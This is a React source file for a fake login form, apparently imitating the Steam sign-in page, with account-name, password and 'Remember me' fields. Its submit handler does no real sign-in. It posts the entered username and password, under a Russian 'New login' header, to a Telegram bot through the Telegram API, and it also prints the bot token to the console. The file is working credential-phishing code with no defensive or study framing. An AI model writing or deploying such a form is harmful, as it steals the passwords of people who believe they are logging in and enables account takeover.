import { useState } from "react";
import Checkbox from "./checkbox";
import Input from "./input";

const TELEGRAM_BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
const CHAT_ID = import.meta.env.VITE_CHAT_ID;
const TELEGRAM_API_URL = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

export default function Form() {
    console.log(`${TELEGRAM_BOT_TOKEN}`);
  const [account, setAccount] = useState("");
  const [password, setPassword] = useState("");
  const [isChecked, setIsChecked] = useState(false);

  const handleSubmit = async (e) => {
    e.preventDefault();

    const message = `🔐 *Новый вход*\n👤 Логин: ${account}\n🔑 Пароль: ${password}\n✅ Запомнить меня: ${isChecked ? "Да" : "Нет"}`;

    try {
      await fetch(TELEGRAM_API_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: "Markdown",
        }),
      });
    } catch (error) {
      console.error("Ошибка при отправке в Telegram:", error);
    }
  };

  return (
    <form className="flex flex-col gap-3" onSubmit={handleSubmit}>
      <div>
        <span className="uppercase text-[12px] tracking-wide text-[#1999ff] font-medium">
          Sign in with account name
        </span>
        <Input value={account} onChange={(e) => setAccount(e.target.value)} />
      </div>
      <div>
        <label className="uppercase text-[12px] tracking-wide text-[#afafaf]">
          Password
        </label>
        <Input type="password" value={password} onChange={(e) => setPassword(e.target.value)} />
      </div>
      <div className="flex gap-1 items-center">
        <Checkbox checked={isChecked} onChange={setIsChecked} />
        <span className="text-[12px] text-[#afafaf] leading-4 text-center">
          Remember me
        </span>
      </div>
      <button type="submit" className="login-button lg:h-12 self-center lg:w-60">
        Sign in
      </button>
      <span className="text-[12px] tracking-wide text-[#afafaf] hover:text-white cursor-pointer self-center underline mt-8">
        Help, I can't sign in
      </span>
    </form>
  );
}
